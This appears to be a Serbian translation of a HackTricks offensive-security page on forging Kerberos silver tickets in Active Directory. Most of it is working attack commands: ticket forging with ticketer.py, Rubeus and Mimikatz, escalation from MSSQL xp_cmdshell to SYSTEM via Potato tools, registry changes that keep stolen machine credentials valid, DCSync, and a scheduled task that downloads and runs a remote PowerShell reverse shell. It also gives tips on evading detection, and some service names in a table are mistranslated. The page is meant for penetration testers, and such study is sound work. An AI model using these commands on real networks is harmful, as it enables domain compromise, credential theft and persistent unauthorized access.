# <span class="translation-source-anchor" id="silver-ticket"></span>Сребрна карта

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="silver-ticket-1"></span>Srebrna karta

Napad **srebrnom kartom** podrazumeva iskorišćavanje servisnih tiketa u okruženjima Active Directory (AD). Ovaj metod se oslanja na **pribavljanje NTLM heša servisnog naloga**, kao što je računarsko ime naloga, radi falsifikovanja tiketa za dodelu usluge (TGS). Pomoću ovog falsifikovanog tiketa napadač može da pristupi određenim mrežnim uslugama, **predstavljajući se kao bilo koji korisnik**, obično s ciljem sticanja administratorskih privilegija. Naglašava se da je korišćenje AES ključeva za falsifikovanje tiketa bezbednije i teže za otkrivanje.<sup>[[1]](#references)[[2]](#references)</sup>

> [!WARNING]
> Srebrne karte je teže otkriti nego zlatne karte, jer zahtevaju samo **heš servisnog naloga**, a ne naloga krbtgt. Međutim, ograničene su na konkretnu uslugu koju ciljaju. Štaviše, dovoljna je i sama krađa korisničke lozinke.
Štaviše, ako kompromitujete **lozinku naloga sa SPN-om** , možete je iskoristiti za pravljenje srebrne karte kojom se predstavljate kao bilo koji korisnik te usluge.

### <span class="translation-source-anchor" id="modern-kerberos-changes-aes-only-domains"></span>Savremene promene Kerberosa (domeni koji koriste samo AES)

- Ažuriranja operativnog sistema Windows počevši od **8. novembra 2022. (KB5021131)** podrazumevano koriste **AES sesijske ključeve** za servisne tikete kada je to moguće, uz postepeno ukidanje RC4. Očekuje se da će RC4 na kontrolerima domena (DC) biti **podrazumevano onemogućen do sredine 2026.**, pa oslanjanje na NTLM/RC4 heševe za srebrne karte sve češće neće uspevati, uz grešku `KRB_AP_ERR_MODIFIED`. Uvek izdvojte **AES ključeve** (`aes256-cts-hmac-sha1-96` / `aes128-cts-hmac-sha1-96`) za ciljni servisni nalog.<sup>[[5]](#references)</sup>
- Ako je atribut servisnog naloga `msDS-SupportedEncryptionTypes` ograničen na AES, morate da falsifikujete kartu pomoću opcije `/aes256` ili `-aesKey`; RC4 (`/rc4` ili `-nthash`) neće raditi čak ni ako imate NTLM heš.<sup>[[6]](#references)</sup>
- gMSA/računarski nalozi rotiraju se svakih 30 dana; pre falsifikovanja izdvojte **trenutni AES ključ** iz LSASS-a, pomoću Secretsdump/NTDS ili DCsync-a.
- OPSEC: podrazumevano trajanje tiketa u alatima često iznosi **10 godina**; podesite realistična trajanja (npr. `-duration 600` minuta) da biste izbegli otkrivanje zbog neuobičajeno dugog trajanja.<sup>[[6]](#references)</sup>

Za pravljenje tiketa koriste se različiti alati, u zavisnosti od operativnog sistema:

### <span class="translation-source-anchor" id="on-linux"></span>U Linuxu

```bash
# Forge with AES instead of RC4 (supports gMSA/machine accounts)
python ticketer.py -aesKey <AES256_HEX> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn <SERVICE_PRINCIPAL_NAME> <USER>
# or read key directly from a keytab (useful when only keytab is obtained)
python ticketer.py -keytab service.keytab -spn <SPN> -domain <DOMAIN> -domain-sid <DOMAIN_SID> <USER>

# shorten validity for stealth
python ticketer.py -aesKey <AES256_HEX> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn cifs/<HOST_FQDN> -duration 480 <USER>

export KRB5CCNAME=/root/impacket-examples/<TICKET_NAME>.ccache
python psexec.py <DOMAIN>/<USER>@<TARGET> -k -no-pass
```

### <span class="translation-source-anchor" id="on-windows"></span>U Windowsu

```bash
# Using Rubeus to request a service ticket and inject (works when you already have a TGT)
# /ldap option is used to get domain data automatically
rubeus.exe asktgs /user:<USER> [/aes256:<HASH> /aes128:<HASH> /rc4:<HASH>] \
  /domain:<DOMAIN> /ldap /service:cifs/<TARGET_FQDN> /ptt /nowrap /printcmd

# Forging the ticket directly with Mimikatz (silver ticket => /service + /target)
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> \
  /aes256:<HASH> /user:<USER> /service:<SERVICE> /target:<TARGET> /ptt"
# RC4 still works only if the DC and service accept RC4
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> \
  /rc4:<HASH> /user:<USER> /service:<SERVICE> /target:<TARGET> /ptt"

# Inject an already forged kirbi
mimikatz.exe "kerberos::ptt <TICKET_FILE>"
.\Rubeus.exe ptt /ticket:<TICKET_FILE>

# Obtain a shell
.\PsExec.exe -accepteula \\<TARGET> cmd
```

Usluga CIFS ističe se kao česta meta za pristup žrtvinom sistemu datoteka, ali se i druge usluge, poput HOST i RPCSS, mogu iskoristiti za izvršavanje zadataka i WMI upite.

### <span class="translation-source-anchor" id="example-mssql-service-mssqlsvc--potato-to-system"></span>Primer: usluga MSSQL (MSSQLSvc) + Potato do SYSTEM-a

Ako imate NTLM heš (ili AES ključ) naloga koji poseduje **registrovani, tačni SPN za SQL uslugu**, ta usluga može da prihvati falsifikovani servisni tiket. Klasa usluge i ime hosta u tiketu moraju da odgovaraju stvarnom SPN-u; nemojte pretpostavljati da svaka instalacija koristi `MSSQLSvc/`. Prijavljeni identitet takođe mora da bude povezan sa SQL prijavom koja ima dozvole potrebne za omogućavanje i pokretanje `xp_cmdshell`. Uspešne `xp_cmdshell` komande izvršavaju se pod identitetom procesa SQL servisa (ili konfigurisanog posrednika za pozivaoce koji nisu sysadmin). Proverite da li je za taj **token procesa** omogućen `SeImpersonatePrivilege` pre nego što razmotrite zaseban Potato put; sama konfiguracija servisa ili SPN to ne dokazuje.<sup>[[4]](#references)</sup>

```bash
# Forge a silver ticket for MSSQLSvc (AES example)
python ticketer.py -aesKey <SQLSVC_AES256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn MSSQLSvc/<host.fqdn>:1433 administrator
export KRB5CCNAME=$PWD/administrator.ccache

# Connect to SQL using Kerberos and run commands via xp_cmdshell
impacket-mssqlclient -k -no-pass <DOMAIN>/administrator@<host.fqdn>:1433 \
  -q "EXEC sp_configure 'show advanced options',1;RECONFIGURE;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell 'whoami'"
```

- Ako rezultujući kontekst ima SeImpersonatePrivilege (što je često slučaj sa servisnim nalozima), upotrebite neku varijantu Potato tehnike da biste dobili SYSTEM:

```bash
# On the target host (via xp_cmdshell or interactive), run e.g. PrintSpoofer/GodPotato
PrintSpoofer.exe -c "cmd /c whoami"
# or
GodPotato -cmd "cmd /c whoami"
```

Više detalja o zloupotrebi MSSQL-a i omogućavanju xp_cmdshell:

{{#ref}}
abusing-ad-mssql.md
{{#endref}}

Pregled Potato tehnika:

{{#ref}}
../windows-local-privilege-escalation/roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="available-services"></span>Dostupne usluge

| Tip usluge                               | Silver tickets za usluge                                                     |
| ------------------------------------------ | -------------------------------------------------------------------------- |
| WMI                                        | <p>ДОМАЋИН</p><p>RPCSS</p>                                                    |
| PowerShell udaljeno upravljanje                        | <p>HOST</p><p>HTTP</p><p>U zavisnosti od OS-a, takođe:</p><p>WSMAN</p><p>RPCSS</p> |
| WinRM                                      | <p>HOST</p><p>HTTP</p><p>U nekim slučajevima možete jednostavno zatražiti: WINRM</p> |
| Planirani zadaci                            | ДОМАЋИН                                                                       |
| Windows deljenje datoteka, kao i psexec            | CIFS                                                                       |
| LDAP operacije, uključujući DCSync           | LDAP                                                                       |
| Windows alati za administraciju udaljenih servera | <p>RPCSS</p><p>LDAP</p><p>CIFS</p>                                         |
| Golden tickets                             | krbtgt                                                                     |

Pomoću **Rubeus** možete **zatražiti sve** ove tikete koristeći parametar:

- `/altservice:host,RPCSS,http,wsman,cifs,ldap,krbtgt,winrm`

### <span class="translation-source-anchor" id="silver-tickets-event-ids"></span>ID-jevi događaja za Silver tikete

- 4624: prijava na nalog
- 4634: odjava sa naloga
- 4672: administratorska prijava
- **Na kontroleru domena nema prethodnog događaja 4768/4769** za istog klijenta/uslugu, što je čest pokazatelj da je falsifikovani TGS direktno prosleđen usluzi.
- Neuobičajeno dugo trajanje tiketa ili neočekivana vrsta šifrovanja (RC4 kada domen zahteva AES) takođe se ističu u podacima 4769/4624.

## <span class="translation-source-anchor" id="persistence"></span>Перзистентност

Da biste sprečili mašine da menjaju lozinku svakih 30 dana, podesite `HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\DisablePasswordChange = 1` ili možete podesiti `HKLM\SYSTEM\CurrentControlSet\Services\NetLogon\Parameters\MaximumPasswordAge` na vrednost veću od 30 dana kako biste odredili period rotacije, odnosno kada lozinku mašine treba promeniti.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="abusing-service-tickets"></span>Zloupotreba servisnih tiketa

U sledećim primerima pretpostavimo da je tiket preuzet lažnim predstavljanjem administratorskog naloga.

### CIFS

Pomoću ovog tiketa moći ćete da pristupite fasciklama `C$` i `ADMIN$` preko **SMB-a** (ako su dostupne) i da kopirate datoteke na deo udaljenog sistema datoteka, na primer ovako:

```bash
dir \\vulnerable.computer\C$
dir \\vulnerable.computer\ADMIN$
copy afile.txt \\vulnerable.computer\C$\Windows\Temp
```

Moći ćete i da dobijete ljusku na hostu ili da izvršavate proizvoljne komande pomoću **psexec**:


{{#ref}}
../lateral-movement/psexec-and-winexec.md
{{#endref}}

### HOST

Uz ovu dozvolu možete da kreirate zakazane zadatke na udaljenim računarima i izvršavate proizvoljne komande:

```bash
#Check you have permissions to use schtasks over a remote server
schtasks /S some.vuln.pc
#Create scheduled task, first for exe execution, second for powershell reverse shell download
schtasks /create /S some.vuln.pc /SC weekly /RU "NT Authority\System" /TN "SomeTaskName" /TR "C:\path\to\executable.exe"
schtasks /create /S some.vuln.pc /SC Weekly /RU "NT Authority\SYSTEM" /TN "SomeTaskName" /TR "powershell.exe -c 'iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1''')'"
#Check it was successfully created
schtasks /query /S some.vuln.pc
#Run created schtask now
schtasks /Run /S mcorp-dc.moneycorp.local /TN "SomeTaskName"
```

### HOST + RPCSS

Pomoću ovih tiketa možete **da izvršavate WMI na žrtvinom sistemu**:

```bash
#Check you have enough privileges
Invoke-WmiMethod -class win32_operatingsystem -ComputerName remote.computer.local
#Execute code
Invoke-WmiMethod win32_process -ComputerName $Computer -name create -argumentlist "$RunCommand"

#You can also use wmic
wmic remote.computer.local list full /format:list
```

Više informacija o alatki **wmiexec** potražite na sledećoj stranici:


{{#ref}}
../lateral-movement/wmiexec.md
{{#endref}}

### <span class="translation-source-anchor" id="host--wsman-winrm"></span>RAČUNAR + WSMAN (WINRM)

Uz WinRM pristup računaru možete **da mu pristupite** , pa čak i da dobijete PowerShell:

```bash
New-PSSession -Name PSC -ComputerName the.computer.name; Enter-PSSession PSC
```

Na sledećoj stranici pogledajte **još načina za povezivanje sa udaljenim hostom pomoću WinRM-a**:


{{#ref}}
../lateral-movement/winrm.md
{{#endref}}

> [!WARNING]
> Imajte na umu da **WinRM mora biti aktivan i da osluškuje** na udaljenom računaru da biste mu pristupili.

### LDAP

Са овом привилегијом можете да избаците базу података контролера домена помоћу **DCSync**:

```
mimikatz(commandline) # lsadump::dcsync /dc:pcdc.domain.local /domain:domain.local /user:krbtgt
```

**Сазнајте више о DCSync-у** на следећој страници:


{{#ref}}
dcsync.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Kerberos: сребрне карте - ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/kerberos-silver-tickets)
- [2] [Kerberos (II): Како напасти Kerberos? - Tarlogic](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [3] [Процес лозинке налога машине - Microsoft Tech Community](https://techcommunity.microsoft.com/blog/askds/machine-account-password-process/396027)
- [4] [HTB Sendai – 0xdf: сребрна карта + Potato путања](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [5] [KB5021131 Kerberos ојачавање и укидање RC4](https://support.microsoft.com/en-us/topic/kb5021131-how-to-manage-the-kerberos-protocol-changes-related-to-cve-2022-37966-fd837ac3-cdec-4e76-a6ec-86e67501407d)
- [6] [Тренутне опције за Impacket ticketer.py (AES/keytab/трајање)](https://kb.offsec.nl/tools/framework/impacket/ticketer-py/)

{{#include ../../banners/hacktricks-training.md}}
